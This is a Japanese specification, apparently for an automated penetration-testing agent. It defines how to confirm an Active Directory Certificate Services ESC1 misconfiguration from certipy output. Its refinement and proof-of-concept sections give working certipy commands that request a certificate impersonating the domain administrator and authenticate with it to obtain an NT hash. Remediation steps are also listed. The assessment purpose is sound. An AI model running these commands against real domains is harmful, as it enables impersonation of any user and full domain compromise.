---
type: adcs_esc1
severity_cap: critical
description: ADCS ESC1 (subjectAltName 制御 + clientAuth EKU テンプレート) の機械的判定基準
---

# ADCS ESC1 Oracle

## 前提データ

`infra-tester-agent` は `scripts/ad/adcs_check.sh` (certipy find) と
escalation の試行結果 (`certipy req` → `certipy auth`) を集約する:

```json
{
  "certipy_find": {
    "domain": "corp.example.com",
    "ca_name": "corp-CA01-CA",
    "ca_dns_name": "ca01.corp.example.com",
    "vulnerable_templates": [
      {
        "name": "User",
        "esc_id": "ESC1",
        "client_auth_eku": true,
        "enrollee_supplies_subject": true,
        "enrollment_rights": ["Domain Users"],
        "manager_approval": false,
        "authorized_signatures_required": 0
      }
    ]
  },
  "request_attempt": {
    "executed": true,
    "tool": "certipy req",
    "template": "User",
    "ca": "corp-CA01-CA",
    "upn_in_san": "administrator@corp.example.com",
    "issued_certificate_path": "workspace/.../administrator.pfx",
    "request_succeeded": true
  },
  "auth_attempt": {
    "executed": true,
    "tool": "certipy auth",
    "pfx": "administrator.pfx",
    "obtained_tgt": true,
    "obtained_nt_hash": true,
    "nt_hash_redacted": "aad3b**:31d6c**",
    "validated_action": "secretsdump_or_dcsync",
    "validated_action_succeeded": true
  },
  "control": {
    "non_priv_template_request_failed": true
  }
}
```

`request_attempt.executed=false` なら inconclusive 止まり。

## required_signals (全て true で confirmed)

### signal-a: vulnerable_template_present
- **evaluator**: `json_path`
- **criterion**:
  - `len(certipy_find.vulnerable_templates) >= 1` AND
  - 少なくとも 1 つで全て true:
    - `client_auth_eku == true`
    - `enrollee_supplies_subject == true`
    - `manager_approval == false`
    - `authorized_signatures_required == 0`
    - `enrollment_rights` に低特権グループが含まれる (`"Domain Users"` / `"Authenticated Users"` 等)
- **false_positive_guards**:
  - `esc_id == "ESC1"` で certipy が明示的にラベリングしていること

### signal-b: certificate_request_succeeds_with_arbitrary_san
- **evaluator**: `json_path`
- **criterion**: `request_attempt.request_succeeded == true` AND `request_attempt.upn_in_san` が低特権ユーザ自身でない
- **false_positive_guards**:
  - `issued_certificate_path` のファイルが存在し非空 (実際に pfx 取得)

### signal-c: pkinit_authentication_yields_target_credentials
- **evaluator**: `json_path`
- **criterion**: `auth_attempt.obtained_tgt == true` AND (`auth_attempt.obtained_nt_hash == true` OR `auth_attempt.validated_action_succeeded == true`)
- **false_positive_guards**:
  - `pfx` が signal-b で発行された証明書と一致
  - `nt_hash_redacted` が空文字でない

## refutation_signals

### signal-r1: no_vulnerable_template
- **evaluator**: `json_path`
- **criterion**: `len(certipy_find.vulnerable_templates) == 0`
- **意味**: ESC1 該当テンプレートが存在しない

### signal-r2: enrollee_supplies_subject_disabled
- **evaluator**: `json_path`
- **criterion**: 全テンプレートで `enrollee_supplies_subject == false`
- **意味**: SAN を要求者が指定できないため任意ユーザ偽装は不可

### signal-r3: manager_approval_required
- **evaluator**: `json_path`
- **criterion**: 全 ESC1 候補で `manager_approval == true` OR `authorized_signatures_required >= 1`
- **意味**: 発行に承認が必要、自動発行不可

## inconclusive_signals

### signal-i1: vulnerable_but_request_not_attempted
- **criterion**: signal-a true、`request_attempt.executed == false`
- **推奨 refine**: `certipy req -u <user>@<domain> -p <pwd> -ca <ca_name> -template <template> -upn administrator@<domain>`

### signal-i2: request_succeeded_auth_pending
- **criterion**: signal-b true、`auth_attempt.executed == false`
- **推奨 refine**: `certipy auth -pfx administrator.pfx -dc-ip <dc>` で TGT/NT hash 取得

### signal-i3: ldap_pkinit_disabled
- **criterion**: `auth_attempt.executed == true` AND `obtained_tgt == false`
- **推奨 refine**: schannel 経由で LDAPS bind を試行 (`certipy auth -ldap-shell`)

## PoC 生成ヒント

confirmed の場合:
- 列挙: `certipy find -u <low_priv>@<domain> -p <pwd> -dc-ip <dc> -vulnerable -enabled`
- 発行: `certipy req -u <low_priv>@<domain> -p <pwd> -ca <ca_name> -template User -upn administrator@<domain>`
- 認証: `certipy auth -pfx administrator.pfx -dc-ip <dc>` → NT hash 取得
- 影響: 任意ドメインユーザ (含 Domain Admin) への偽装、AD 完全侵害
- 修復: テンプレートの `Enrollee Supplies Subject` フラグを無効化 / Manager Approval 必須化 / 低特権グループからの enroll 権限剥奪
